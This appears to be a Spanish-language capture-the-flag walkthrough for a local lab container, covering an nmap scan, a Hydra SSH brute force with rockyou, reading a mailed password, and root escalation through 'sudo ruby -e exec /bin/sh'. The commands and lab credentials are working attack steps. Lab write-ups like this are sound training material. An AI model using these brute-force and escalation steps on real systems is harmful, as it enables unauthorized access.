Ip objetivo: 172.17.0.2

Hacemos un escaneo de puertos con el siguiente comando

❯ sudo nmap -T5 -sS -p- 172.17.0.2
[sudo] contraseña para eyeslight: 
Starting Nmap 7.991 ( https://nmap.org ) at 2026-09-24 16:39 -0600
Nmap scan report for 172.17.0.2
Host is up (0.0000020s latency).
Not shown: 65533 closed tcp ports (reset)
PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http
MAC Address: 46:A2:37:BB:B9:95 (Unknown)

Nmap done: 1 IP address (1 host up) scanned in 2.87 seconds

Podemos ver que hay 2 puertos y uno tiene el http veamos que hay en la pagina

*listar puertos en tabla*

![[Pagina_blanco.png]]
Una simple pagina en blanco pero y si la inspeccionamos...
![[Pagina_inspeccion.png]]

De: Juan
Para: Camilo
te eh dejado un correo es importante...

Interesante acabamos de descubrir 2 usuarios pero veamos si con fuerza bruta nos deja entrar con alguno

Usando hydra obtenemos las credencias y nos conectamos por medio de ssh

hydra -l camilo -P /usr/share/seclists/Passwords/Leaked-Databases/rockyou.txt.tar.gz ssh://172.17.0.2
Hydra v9.7 (c) 2023 by van Hauser/THC & David Maciejak - Please do not use in military or secret service organizations, or for illegal purposes (this is non-binding, these *** ignore laws and ethics anyway).

Hydra (https://github.com/vanhauser-thc/thc-hydra) starting at 2026-09-24 16:51:44
[WARNING] Many SSH configurations limit the number of parallel tasks, it is recommended to reduce the tasks: use -t 4
[DATA] max 16 tasks per 1 server, overall 16 tasks, 14344398 login tries (l:1/p:14344398), ~896525 tries per task
[DATA] attacking ssh://172.17.0.2:22/
[22][ssh] host: 172.17.0.2   login: camilo   password: password1
1 of 1 target successfully completed, 1 valid password found
[WARNING] Writing restore file because 1 final worker threads did not complete until end.
[ERROR] 1 target did not resolve or could not be connected
[ERROR] 0 target did not complete
Hydra (https://github.com/vanhauser-thc/thc-hydra) finished at 2026-09-24 16:51:48
~ 16:51 took 3s 
❯ ssh camilo@172.17.0.2
@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@
@    WARNING: REMOTE HOST IDENTIFICATION HAS CHANGED!     @
@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@
IT IS POSSIBLE THAT SOMEONE IS DOING SOMETHING NASTY!
Someone could be eavesdropping on you right now (man-in-the-middle attack)!
It is also possible that a host key has just been changed.
The fingerprint for the ED25519 key sent by the remote host is
SHA256:52z4CT20OpL7G8YfPhcdERem6Sq+z8868LngvNGXRlA.
Please contact your system administrator.
Add correct host key in /home/eyeslight/.ssh/known_hosts to get rid of this message.
Offending ECDSA key in /home/eyeslight/.ssh/known_hosts:3
Host key for 172.17.0.2 has changed and you have requested strict checking.
Host key verification failed.

~ 16:53 
❯ sudo ssh camilo@172.17.0.2
** WARNING: connection is not using a post-quantum key exchange algorithm.
** This session may be vulnerable to "store now, decrypt later" attacks.
** The server may need to be upgraded. See https://openssh.com/pq.html
camilo@172.17.0.2's password: 
$ 

Una ves loggeados como camilo recordemos que juan nos dejo un correo super importante asi que nos dirijimos a esa ruta y leemos el correo que nos enviaron

$ cd /var/mail
$ ls -la
total 0
drwxrwsr-x 1 root mail 12 Apr 25  2024 .
drwxr-xr-x 1 root root  6 Apr 25  2024 ..
drwxr-sr-x 1 root mail 20 Apr 25  2024 camilo
$ cd camilo 
$ ls -la
total 4
drwxr-sr-x 1 root mail  20 Apr 25  2024 .
drwxrwsr-x 1 root mail  12 Apr 25  2024 ..
-rw-r--r-- 1 root mail 144 Apr 25  2024 correo.txt
$ cat correo.txt
Hola Camilo,

Me voy de vacaciones y no he terminado el trabajo que me dio el jefe. Por si acaso lo pide, aquí tienes la contraseña: 2k84dicb <--- *ocultar con el formato de github*

Tenemos la contraseña del otro usuario asi que cambiamos a ese y usamos sus credenciales

$ cd
$ su juan
Password: 
$ whoami
juan

Veamos que privilegios tiene este usuario
$ sudo -l 
Matching Defaults entries for juan on 311aa338c87b:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User juan may run the following commands on 311aa338c87b:
    (ALL) NOPASSWD: /usr/bin/ruby

Vemos que podemos usar root sin contraseña en la siguiente ruta, entonces usaremos nuestro sitio de confianza para este tipo escalabilidad de privilegios

```
$ sudo ruby -e 'exec "/bin/sh"'  
# whoami
root
```

# Recursos

https://gtfobins.org/gtfobins/ruby/#shell

